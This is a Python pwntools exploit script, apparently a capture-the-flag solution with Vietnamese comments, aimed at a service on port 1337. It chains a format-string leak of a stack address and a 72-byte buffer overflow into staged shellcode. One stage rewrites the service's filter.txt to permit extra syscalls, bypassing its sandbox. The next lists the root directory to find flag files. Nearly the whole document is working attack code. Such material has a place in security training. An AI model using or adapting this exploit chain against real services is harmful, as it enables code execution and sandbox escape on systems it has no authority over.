from pwn import *
import re

context.arch = 'amd64'
context.log_level = 'debug'

HOST = '10.42.77.10'
PORT = 1337

def run_stage(payload_stage2):
    p = remote('10.42.77.10', 1337)
    
    leak_payload = b"%1$p.A".ljust(72, b"a") + b"\xa7"
    p.sendafter(b"move: ", leak_payload)
    p.recvuntil(b"0x")
    buffer_addr = int(p.recvuntil(b".A")[:-2], 16)
    p.recvuntil(b"move: ")
    
    stage1 = asm("""
        xor edi, edi
        mov rsi, rsp
        xor edx, edx
        mov dh, 0x10
        xor eax, eax
        syscall
        jmp rsp
    """)
    payload = stage1.ljust(72, b"\x90") + p64(buffer_addr)
    p.send(payload.ljust(96, b"\x90"))
    
    sleep(0.5)
    p.send(b"\x90" * 32 + payload_stage2)
    return p


# Overwrite filter.txt thêm các Syscall: 257(openat), 217(getdents64), 20(writev), 40(sendfile)
overwrite_filter_asm = asm("""
    lea rdi, [rip + filename]
    mov rsi, 0x201
    xor rdx, rdx
    mov rax, 2
    syscall
    
    mov rdi, rax
    lea rsi, [rip + rules]
    mov rdx, 23
    mov rax, 1
    syscall
    
    xor rdi, rdi
    mov rax, 60         /* syscall: exit */
    syscall

filename:
    .asciz "./filter.txt"
rules:
    .ascii "2\\n1\\n257\\n217\\n20\\n40\\n0\\n60\\n" /* Đổi thành .ascii để không đính kèm byte \0 */
""")

p1 = run_stage(overwrite_filter_asm)
sleep(1)
p1.close()

scan_dir_asm = asm("""
    /* openat(AT_FDCWD, "/", O_RDONLY | O_DIRECTORY) */
    mov rdi, -100
    lea rsi, [rip + slash]
    mov rdx, 0x10000
    mov rax, 257
    syscall
    mov r12, rax

    /* getdents64(fd, buf, 0x1000) */
    sub rsp, 0x1000
    mov rsi, rsp
    mov rdi, r12
    mov rdx, 0x1000
    mov rax, 217
    syscall

    /* writev(1, iov, 1) */
    push rax
    push rsi
    mov rsi, rsp
    mov rdi, 1
    mov rdx, 1
    mov rax, 20
    syscall

inf_loop:
    jmp inf_loop

slash:
    .asciz "/"
""")

# Chạy Phase 2
p2 = run_stage(scan_dir_asm)
try:
    out = p2.recvall(timeout=3)
    flags = re.findall(b'flag[a-zA-Z0-9_.-]+', out)
    if flags:
        print("\nFound flag file:")
        for f in set(flags):
            print(" =>", f.decode('utf-8', 'ignore'))
    else:
        print("\nRaw:", out)
except Exception as e:
    print("Output:", e)